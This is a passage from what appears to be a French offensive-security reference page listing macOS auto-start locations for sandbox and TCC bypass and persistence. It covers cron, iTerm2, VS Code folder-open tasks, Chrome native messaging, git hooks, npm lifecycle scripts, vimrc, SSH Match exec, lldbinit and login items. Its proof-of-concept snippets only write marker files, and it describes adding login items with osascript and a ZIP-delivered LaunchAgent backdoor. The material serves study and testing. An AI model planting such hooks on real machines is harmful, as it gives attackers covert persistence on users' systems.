L’entrée de l’utilisateur root est stockée dans **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`**

## Contournement conditionnel du sandbox

> [!TIP]
> Vous trouverez ici des emplacements de démarrage utiles pour le **contournement du sandbox**, qui permettent d’exécuter simplement quelque chose en **l’écrivant dans un fichier** et en **espérant que certaines conditions peu courantes soient réunies**, comme la présence de **programmes spécifiques**, des actions ou des environnements d’utilisateurs « inhabituels ».

### Cron

**Writeup** : [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Cependant, vous devez pouvoir exécuter le binaire `crontab`
  - Ou être root
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- **`/usr/lib/cron/tabs/`**
  - L’accès direct en écriture nécessite les privilèges root. Ces privilèges ne sont pas nécessaires si vous pouvez exécuter `crontab <file>`
  - **Déclencheur** : La planification dans la crontab installée. `at` et `periodic` sont des mécanismes distincts présentés ci-dessous.

#### Description et exploitation

Listez les tâches cron de l’**utilisateur actuel** avec :

```bash
crontab -l
```

Le plist launchd du daemon cron du système contient une entrée `QueueDirectories` pour `/usr/lib/cron/tabs` ; c’est là que sont conservés les crontabs des utilisateurs installés. L’inspection des crontabs des autres utilisateurs nécessite les privilèges root :

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

Dans un compte jetable, une entrée cron utilisateur ne contenant qu’un marqueur peut être installée avec `crontab`, puis supprimée après observation. L’exécution de `crontab <file>` **remplace l’intégralité de la crontab existante du compte** : sauvegardez-la et restaurez-la si le compte n’est pas jetable :<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- Utile pour contourner sandbox : [✅](https://emojipedia.org/check-mark-button)
- TCC bypass : [✅](https://emojipedia.org/check-mark-button)
  - iTerm2 avait l’habitude de disposer d’autorisations TCC

#### Emplacements

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **Déclencheur** : démarrer iTerm2 avec un script d’API Python compatible dans ce dossier
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **Déclencheur** : démarrer iTerm2 ; le hook de démarrage AppleScript est documenté séparément
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **Déclencheur** : créer une session avec le profil dont la commande ou le texte initial invoque le payload

#### Description et exploitation

Le [guide actuel de l’API Python d’iTerm2](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) documente les scripts **Python** à exécution automatique dans `~/Library/Application Support/iTerm2/Scripts/AutoLaunch`. Il ne confirme pas qu’un fichier `.sh` exécutable quelconque placé dans ce dossier soit exécuté. Pour un compte jetable, enregistrez ceci sous `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py` :

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

Le [guide actuel d’AppleScript d’iTerm2](https://iterm2.com/documentation-scripting.html) documente séparément `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`, avec un chemin de secours historique `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt` lorsque le dossier moderne n’existe pas. Un AppleScript contenant uniquement un marqueur est :

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

Ces exemples de scripts ont été vérifiés par rapport à la documentation d’iTerm2, mais n’ont pas été exécutés dans la session de bureau active. Après les tests dans un compte jetable, supprimez le script de test et `/tmp/ht-iterm-autolaunch-marker` ou `/tmp/iterm2-autolaunchscpt`, selon le cas.

Les préférences d’iTerm2 situées dans **`~/Library/Preferences/com.googlecode.iterm2.plist`** peuvent spécifier une commande de profil ou un texte initial. Ce dernier est saisi dans une session ; son exécution dépend de l’interprétation par un shell. [La documentation des profils d’iTerm2](https://iterm2.com/documentation-preferences-profiles-general.html) décrit la commande exécutée lors de la création d’une nouvelle session avec ce profil.

Ce paramètre peut être configuré dans les réglages d’iTerm2 :

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

Et la commande est reflétée dans les préférences :

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

Pour une évaluation sans risque, inspectez le profil sélectionné dans les réglages d’iTerm2 ou lisez une copie de son fichier de préférences. Modifier `Initial Text` dans un profil actif affecterait les sessions d’un utilisateur ; aucune préférence n’a donc été modifiée sur le Mac utilisé pour la recherche.

### xbar

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Mais xbar doit être installé
- TCC bypass : [✅](https://emojipedia.org/check-mark-button)
  - Il demande les autorisations d’accessibilité

#### Emplacement

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **Déclencheur** : une fois xbar lancé

#### Description

Si le programme populaire [**xbar**](https://github.com/matryer/xbar) est installé, il est possible d’écrire un script shell dans **`~/Library/Application\ Support/xbar/plugins/`** qui sera exécuté au démarrage de xbar :<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**Writeup** : [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- Utile pour bypasser le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Mais Hammerspoon doit être installé
- Bypass TCC : [✅](https://emojipedia.org/check-mark-button)
  - Il demande les autorisations d’accessibilité

#### Emplacement

- **`~/.hammerspoon/init.lua`**
  - **Déclencheur** : Dès que Hammerspoon est exécuté

#### Description

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon) sert de plateforme d’automatisation pour **macOS**, en s’appuyant sur le **langage de script LUA**. Il prend notamment en charge l’intégration de code AppleScript complet et l’exécution de scripts shell, ce qui améliore considérablement ses capacités de script.<sup>[[13]](#references)</sup>

L’application recherche un seul fichier, `~/.hammerspoon/init.lua`, et exécute le script au démarrage.

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Mais BetterTouchTool doit être installé
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - Il demande les autorisations Automation-Shortcuts et Accessibility

#### Emplacement

- Un fichier script **déjà référencé** par un préréglage BetterTouchTool activé, ou la configuration de ce préréglage dans `~/Library/Application Support/BetterTouchTool/`. Le chemin exact du script dépend de la configuration du préréglage.

[La référence des actions de BetterTouchTool](https://docs.folivora.ai/docs/actions/action-definitions/) décrit les actions de script shell et de commande en arrière-plan. L’événement configuré — clavier, souris, tactile, widget ou autre — doit se produire lorsque le préréglage concerné est actif ; [son guide des déclencheurs](https://docs.folivora.ai/docs/configuration/new-trigger/) décrit cette association. Un fichier quelconque dans le répertoire de support de l’application ne constitue pas un déclencheur. Une action déjà configurée qui charge un script externe accessible en écriture constitue une cible write-to-execution plus restreinte. Le code s’exécute avec le compte utilisateur de BetterTouchTool, sous réserve des autorisations macOS effectivement accordées. BetterTouchTool était absent de `/Applications` sur le Mac de recherche ; aucun préréglage n’a donc été modifié ni exécuté localement.

### Alfred

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Mais Alfred doit être installé
- Contournement de TCC : [✅](https://emojipedia.org/check-mark-button)
  - Il demande les autorisations Automation, Accessibility et même Full-Disk

#### Emplacement

- Un script ou fichier **déjà référencé** par un workflow Alfred installé, ou ce workflow dans le répertoire `Alfred.alfredpreferences` configuré par l’utilisateur. Le répertoire des préférences peut être synchronisé et son chemin n’est pas universel.

[Le guide des workflows d’Alfred](https://www.alfredapp.com/help/workflows/) décrit le prérequis Powerpack et l’installation via son interface. Le raccourci clavier, le mot-clé ou tout autre déclencheur configuré pour un workflow installé doit être activé ; [l’exemple de raccourci clavier d’Alfred](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) montre une action de script. [La référence de l’environnement d’Alfred](https://www.alfredapp.com/help/workflows/script-environment-variables/) expose le chemin des préférences sélectionné sous `alfred_preferences`. Déposer un fichier de workflow non enregistré dans un répertoire quelconque ne prouve pas qu’il sera installé ou exécuté. Le code s’exécute avec le compte de l’utilisateur connecté à Alfred, avec les autorisations macOS effectivement accordées. Alfred était absent de `/Applications` sur le Mac de recherche ; cette possibilité a donc été évaluée uniquement à partir de la documentation.

### Commandes de script Raycast et actualisation des extensions

- **Cible d’écriture :** Un script exécutable dans un répertoire **déjà ajouté** sous Raycast Settings → Script Commands. Raycast ne parcourt pas un répertoire nouvellement créé quelconque. [Le guide des commandes de script de Raycast](https://manual.raycast.com/script-commands) décrit l’enregistrement d’un répertoire.
- **Déclencheur et identité :** Un utilisateur lance la commande indexée, un raccourci clavier ou un fallback configuré la lance, ou Raycast actualise un script `inline` selon son `@raycast.refreshTime` configuré. Le script s’exécute avec le compte de l’utilisateur connecté à Raycast, par l’intermédiaire de son interpréteur. La [référence des métadonnées en amont](https://github.com/raycast/script-commands#metadata) limite l’actualisation automatique aux commandes inline, et [le manifeste d’extensions de Raycast](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) prend séparément en charge un `interval` pour les commandes d’extension installées `no-view` ou `menu-bar`. Le simple ajout d’une commande de script normale ne la programme pas.

Pour un compte jetable disposant d’un répertoire de scripts enregistré, voici un script inline qui ne fait qu’écrire un marqueur :

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

Enregistrez-le dans le répertoire enregistré, rendez-le exécutable et laissez Raycast actualiser son contenu. Supprimez ensuite ce fichier et `/tmp/ht-raycast-refresh-marker`. Raycast n’a pas été trouvé sous son nom habituel dans `/Applications` sur le Mac de recherche ; cette méthode est donc documentée, mais n’a pas été exécutée localement. Les autorisations d’accessibilité, d’automatisation et d’accès aux fichiers restent soumises aux invites d’autorisation de macOS.

### Tâches automatiques d’espace de travail de Visual Studio Code

- **Cible d’écriture :** `.vscode/tasks.json` dans un espace de travail que l’utilisateur ouvrira.
- **Déclencheur :** Ouverture de cet espace de travail dans VS Code, uniquement si le dossier est approuvé **et** que les tâches automatiques ont été autorisées. Un espace de travail non approuvé n’exécute jamais de tâches automatiques ; par défaut, l’application demande l’autorisation de l’utilisateur avant la première exécution automatique. La [documentation sur les tâches de VS Code](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) et la [documentation sur l’approbation des espaces de travail](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) décrivent ces deux conditions.
- **Identité d’exécution :** Le compte de l’utilisateur de VS Code, via le processus de tâche configuré. Il s’agit d’une exécution propre à l’application, et non d’une persistance à la connexion.

Dans un **nouvel espace de travail jetable**, placez cette tâche qui ne fait qu’écrire un marqueur dans `.vscode/tasks.json` :

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

Après avoir ouvert l’espace de travail approuvé et autorisé les tâches automatiques, vérifiez la présence de `.autostart-task-ran`. Supprimez l’entrée de tâche et le marqueur pour nettoyer. **Cela a été vérifié à partir de la documentation de Microsoft et du bundle installé de VS Code 1.139.1 ; cela n’a pas été exécuté dans la session de bureau active.**

### Hôtes Chrome Native Messaging

- **Cible d’écriture :** `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json` pour l’utilisateur actuel, ou `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` pour tous les utilisateurs (écriture nécessitant des droits administrateur). Chromium et Chrome for Testing utilisent des répertoires différents ; consultez [le tableau des chemins actuel de Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location).
- **Déclenchement :** Une extension Chrome installée disposant de la permission `nativeMessaging` appelle `chrome.runtime.connectNative()` ou `chrome.runtime.sendNativeMessage()` en utilisant le nom d’hôte exact indiqué dans le manifeste. Chrome démarre alors l’exécutable de l’hôte. Ouvrir Chrome seul n’exécute pas un nouvel hôte natif arbitraire ; créer un manifeste sans extension appelante ne fait rien. [Le guide Chrome sur native messaging](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) décrit cette poignée de main.
- **Identité d’exécution :** Le compte de l’utilisateur Chrome. Le manifeste doit indiquer un chemin absolu vers l’exécutable et autoriser explicitement l’origine de l’extension appelante.

Dans un compte de navigateur jetable avec une extension de test, la paire de fichiers suivante illustre le lien entre écriture et exécution. Le nom de fichier du manifeste doit correspondre à son champ `name`, et `TEST_EXTENSION_ID` doit être remplacé par l’identifiant réel de cette extension :

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

Enregistrez ce JSON sous `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`. L’exécutable uniquement destiné au marqueur, indiqué dans le `path` du manifeste, peut contenir :

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

Après que l’extension de test a appelé `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` depuis son service worker ou sa page d’extension, le marqueur confirme que le host a démarré. Ce host minimal n’implémente pas le protocole de réponse de Chrome avec préfixe de longueur ; l’extension peut donc signaler une erreur de messagerie après l’écriture du marqueur. Supprimez le manifeste, le host et le marqueur de test pour nettoyer. Sur macOS 26.5.2, l’application Chrome et les deux répertoires de manifestes étaient présents ; **le profil Chrome actif n’a pas été modifié ni utilisé**.

### Commandes d’événements clavier Karabiner-Elements

- **Cible d’écriture :** `~/.config/karabiner/karabiner.json` dans un compte où Karabiner-Elements est installé et en cours d’exécution. Le [guide de Karabiner sur l’emplacement du fichier](https://karabiner-elements.pqrs.org/docs/json/location/) indique que l’application surveille ce fichier et le recharge après une écriture. Les fichiers JSON dans `assets/complex_modifications` ne sont que des préréglages importables ; écrire simplement un fichier à cet emplacement n’active pas une règle.
- **Déclencheur :** L’événement clavier configuré, une fois la règle activée. La [référence de `to.shell_command`](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) décrit l’exécution de commandes. Il ne s’agit pas d’une exécution de code à l’ouverture de session ni à chaque écriture de fichier.
- **Identité d’exécution :** L’utilisateur connecté qui exécute le processus utilisateur de Karabiner. Les autorisations propres à l’application et tout accès TCC dépendent de l’application et de sa version.

Pour un compte de test jetable, ajoutez cet objet de règle au tableau `complex_modifications.rules` du profil sélectionné dans `karabiner.json`, en conservant le reste de ce profil. Appuyez sur F18 pour créer un marqueur inoffensif, puis supprimez cette règle et le marqueur. F18 permet d’éviter de remplacer une touche de frappe ordinaire :

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

Karabiner-Elements n’était pas installé dans `/Applications` sur la machine de test macOS 26.5.2 ; il s’agit donc d’une PoC étayée par la documentation, et non d’un résultat d’exécution local.

### Git hooks dans un dépôt local

- **Cible d’écriture :** Un hook exécutable tel que `<repo>/.git/hooks/post-checkout`. Si `core.hooksPath` a déjà été défini, utilisez plutôt le répertoire configuré. Un hook ajouté comme fichier source ordinaire suivi par Git n’est pas automatiquement installé dans un clone.
- **Déclenchement :** L’opération Git correspondante. Par exemple, `post-checkout` s’exécute après `git checkout` ou `git switch`, et peut aussi s’exécuter après la création d’un clone ou d’un worktree. [La référence des hooks de Git](https://git-scm.com/docs/githooks) répertorie les événements et l’exigence du bit exécutable ; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) modifie le répertoire de recherche.
- **Identité d’exécution :** Le compte qui exécute Git. Le hook ne peut s’exécuter que si le répertoire des hooks effectif du dépôt est accessible en écriture par l’acteur et que l’utilisateur effectue ensuite l’opération Git correspondante.

Cette PoC, qui se limite à créer un marqueur, crée un dépôt entièrement jetable, installe un hook et change de branche. Elle a été exécutée avec succès avec Apple Git 2.50.1 sur macOS 26.5.2 :

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### Scripts de cycle de vie npm dans un projet

- **Cible d’écriture :** la map `scripts` du `package.json` d’un projet modifiable, ou celle d’un package de dépendance installé dont l’utilisateur exécutera le script de cycle de vie. Il s’agit d’un hook de workflow de développement, pas d’une exécution déclenchée par l’ouverture d’un répertoire.
- **Déclenchement et identité :** un `npm install` ou `npm ci` ultérieur, si les scripts de cycle de vie sont autorisés, exécute `preinstall`, `install` et `postinstall` avec les droits de l’utilisateur qui lance npm. Un `npm run <name>` ordinaire exécute également les scripts `pre<name>` et `post<name>` correspondants. [npm's lifecycle reference](https://docs.npmjs.com/cli/v11/using-npm/scripts) répertorie les événements ; [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) peut désactiver les scripts de cycle de vie à l’installation. La version et les paramètres de politique peuvent modifier ce qui est autorisé ; vérifiez donc la version de npm ciblée.

Cette PoC avec marqueur uniquement a été exécutée avec npm installé localement, dans un répertoire vide et jetable. Elle ne télécharge aucune dépendance et ne modifie pas le projet d’un utilisateur :

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

This est distinct des fichiers de démarrage de l’interpréteur Python : npm doit effectuer l’action d’installation ou d’exécution concernée, tandis que le code `site` de Python peut être chargé lors d’un lancement ordinaire de l’interpréteur. De même, les cibles génériques `Makefile` et les définitions de tâches de build nécessitent que l’utilisateur ou un outil déjà configuré invoque cette cible ; elles ne constituent pas des mécanismes distincts de démarrage automatique du système d’exploitation.

### Configuration de démarrage de Vim

- **Cible d’écriture :** `~/.vimrc` pour l’utilisateur qui lancera Vim (ou un autre fichier de démarrage choisi selon l’ordre d’initialisation de Vim). [La référence de démarrage de Vim](https://vimhelp.org/starting.txt.html) documente ce fichier ainsi que les substitutions `VIMINIT`/`EXINIT`.
- **Déclencheur :** Un lancement ultérieur ordinaire de Vim qui charge cette configuration. L’option `-u NONE` de Vim contourne le vimrc de l’utilisateur. Il s’agit d’une exécution propre à l’éditeur, et non d’un déclencheur de connexion au système d’exploitation.
- **Identité d’exécution :** Le compte de l’utilisateur de Vim.

Le PoC isolé suivant a été exécuté avec `/usr/bin/vim` de macOS ; il n’écrit aucune préférence Vim ni aucun document ouvert réels :

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovim dispose d'un chemin de configuration utilisateur distinct, `$XDG_CONFIG_HOME/nvim/init.lua` ou `init.vim`, et charge également des scripts dans ses répertoires runtime `plugin/`, conformément à sa [documentation de démarrage](https://neovim.io/doc/user/starting/). Neovim n'était pas installé sur la machine de test macOS 26.5.2 ; cette variante n'y a donc pas été exécutée.

### Commandes de configuration du client SSH

- **Cible d'écriture :** `~/.ssh/config`, ou un autre fichier qu'il inclut déjà. Il s'agit d'un fichier de configuration **client**, distinct du fichier côté serveur `~/.ssh/rc` décrit ci-dessous.
- **Déclenchement :** une invocation de `ssh` correspondant à la configuration. `Match exec` exécute une commande locale pendant que le client évalue sa configuration, y compris avec `ssh -G`, qui affiche la configuration sans se connecter. `ProxyCommand` s'exécute lorsque le client établit une connexion correspondante. `LocalCommand` ne s'exécute qu'après une connexion réussie et nécessite `PermitLocalCommand yes` (la valeur par défaut est `no`). Ces commandes ont des moments d'exécution et des prérequis différents ; une écriture seule ne les exécute pas. Voir la documentation amont [OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5).
- **Identité d'exécution :** l'utilisateur local qui exécute `ssh`. Un hôte correspondant, un fichier de configuration applicable et toute connexion requise sont nécessaires. `ssh -F` permet de sélectionner un autre fichier de configuration.

Cette PoC avec marqueur uniquement a été exécutée avec le client SSH d'Apple sur macOS 26.5.2. `-G` teste `Match exec` sans établir de connexion réseau ni lire la configuration SSH réelle de l'utilisateur :

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### Fichiers d’initialisation du débogueur

- **Cible d’écriture :** `~/.lldbinit` ou le fichier spécifique à l’application de priorité supérieure, tel que `~/.lldbinit-lldb`. LLDB en lit un au démarrage du débogueur. Par défaut, un fichier `.lldbinit` dans le répertoire courant n’est **pas** exécuté ; l’utilisateur doit activer `target.load-cwd-lldbinit` ou passer `--local-lldbinit`. Voir le [manuel LLDB](https://lldb.llvm.org/man/lldb.html).
- **Déclenchement et identité :** l’utilisateur démarre LLDB sans `--no-lldbinit` ; les commandes s’exécutent sous son identité. Le simple fait d’ouvrir un projet n’implique pas que le fichier `.lldbinit` du projet soit exécuté.

Le test avec marqueurs uniquement suivant a été exécuté avec LLDB sur macOS 26.5.2, dans un répertoire personnel et un répertoire de travail isolés :

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

Pour **GDB**, la [documentation amont sur le démarrage](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) répertorie `$HOME/Library/Preferences/gdb/gdbinit`, puis `~/.gdbinit` sur macOS. Un fichier `.gdbinit` dans le répertoire courant est soumis au [chemin sécurisé de chargement automatique](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html), et `-nx`/`-nh` désactivent les fichiers d’initialisation. GDB n’était pas installé sur le Mac de test ; cette variante n’a donc pas été testée localement.

### SSHRC

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Mais ssh doit être activé et utilisé
- Contournement TCC : [✅](https://emojipedia.org/check-mark-button)
  - L’utilisation de SSH permet d’obtenir l’accès FDA

#### Emplacement

- **`~/.ssh/rc`**
  - **Déclencheur** : connexion via ssh
- **`/etc/ssh/sshrc`**
  - Root requis
  - **Déclencheur** : connexion via ssh

> [!CAUTION]
> Activer ssh nécessite un accès complet au disque :
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### Description et exploitation

Par défaut, sauf si `PermitUserRC no` est défini dans `/etc/ssh/sshd_config`, lorsque l’utilisateur **se connecte via SSH**, les scripts **`/etc/ssh/sshrc`** et **`~/.ssh/rc`** sont exécutés.<sup>[[14]](#references)</sup>

### **Éléments d’ouverture de session**

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Mais vous devez exécuter `osascript` avec des arguments
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacements

- **App d’assistance enregistrée pour l’ouverture de session :** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (emplacement courant pour les éléments intégrés).
  - **Déclenchement :** L’enregistrement peut démarrer immédiatement l’app d’assistance ; elle se lancera ensuite lors des prochaines ouvertures de session, sous réserve d’approbation.
- **Agent/daemon intégré enregistré :** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` ou `Contents/Library/LaunchDaemons/<name>.plist`.
  - **Déclenchement :** Un agent approuvé peut démarrer lors de son enregistrement et aux ouvertures de session suivantes ; un daemon approuvé démarre au démarrage. Un daemon nécessite l’approbation d’un administrateur.

#### Description

Dans **Réglages Système → Général → Éléments d’ouverture et extensions**, les utilisateurs peuvent consulter les éléments d’ouverture de session et d’arrière-plan. macOS 13 et les versions ultérieures fournissent [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) pour enregistrer les éléments d’ouverture de session, les agents de lancement et les daemons de lancement intégrés. Le comportement de sa méthode [`register()`](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) varie selon le type et l’état d’approbation. **Placer une app d’assistance dans un bundle d’app ne suffit pas à enregistrer un nouvel élément d’ouverture de session.** À l’inverse, si l’exécutable d’une app d’assistance déjà enregistrée est accessible en écriture, le modifier peut affecter son prochain lancement sans nouvel enregistrement ; vérifiez d’abord le chemin réel et les contrôles de signature du code.

Voici une méthode en lecture seule pour rechercher des apps d’assistance intégrées sur un Mac ; elle n’enregistre ni ne lance aucune d’entre elles :

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

Pour un plist de lancement intégré à une app, résolvez `BundleProgram` **par rapport à la racine du bundle de l’app** (par exemple `Contents/MacOS/Helper`), comme le précise le [guide de migration Service Management d’Apple](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos). Un inventaire en lecture seule de `/Applications` sur le Mac de recherche a trouvé 14 entrées helper intégrées et cinq déclarations `BundleProgram` ; les cinq cibles ont été résolues, et deux ont réussi un test d’écriture par l’utilisateur. Ce test ne permet **pas** d’établir que l’un ou l’autre helper est enregistré, activé, exécutable après validation de la signature ou accessible depuis un sandbox. `sfltool dumpbtm` a répertorié 150 enregistrements nommés sur ce Mac ; c’est un outil d’inspection, pas un test indiquant que chaque enregistrement est actif.

Les anciens éléments d’ouverture de session peuvent également être gérés via les événements Apple. Il est possible de les répertorier, d’en ajouter et d’en supprimer depuis la ligne de commande, mais leur ajout modifie la configuration persistante d’ouverture de session de l’utilisateur et peut nécessiter une autorisation Automation :<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` est un détail d’implémentation, et non un emplacement pris en charge pour installer une charge utile en écrivant simplement un fichier. Pour les nouveaux helpers, l’ancienne API `SMLoginItemSetEnabled` a été remplacée par `SMAppService` ; le chemin `/var/db/com.apple.xpc.launchd/loginitems.501.plist` mentionné auparavant dans cette page était absent de la machine de test macOS 26.5.2. Pour évaluer les éléments d’ouverture modernes, utilisez l’API d’enregistrement et l’état de l’interface système, plutôt que de supposer qu’un chemin de base de données existe.

### ZIP comme élément d’ouverture

(Voir la section précédente sur les éléments d’ouverture, il s’agit d’une extension)

Si vous stockez un fichier **ZIP** comme **élément d’ouverture**, **`Archive Utility`** l’ouvrira. Si, par exemple, l’archive ZIP était stockée dans `~/Library` et contenait le dossier **`LaunchAgents/file.plist`** avec une backdoor, ce dossier sera créé (il n’existe pas par défaut) et le plist sera ajouté. Ainsi, à la prochaine ouverture de session de l’utilisateur, la **backdoor indiquée dans le plist sera exécutée**.

Une autre option serait de créer les fichiers **`.bash_profile`** et **`.zshenv`** dans le dossier HOME de l’utilisateur ; ainsi, cette technique fonctionnerait même si le dossier LaunchAgents existe déjà.

### At

Compte rendu : [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- Utile pour contourner le sandbox : [✅](https://emojipedia.org/check-mark-button)
  - Mais vous devez **exécuter** **`at`** et il doit être **activé**
